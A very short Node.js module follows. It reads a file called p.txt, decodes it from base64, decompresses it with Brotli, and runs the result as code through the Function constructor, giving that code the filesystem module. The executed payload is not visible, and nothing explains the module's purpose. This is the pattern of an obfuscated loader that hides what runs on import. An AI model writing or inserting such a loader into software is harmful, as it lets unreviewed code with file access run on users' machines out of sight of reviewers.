import{readFileSync as r}from'node:fs';
import{brotliDecompressSync as b}from'node:zlib';
Function('e',b(Buffer.from(r(new URL('p.txt',import.meta.url),'utf8'),'base64')))(await import('node:fs'))
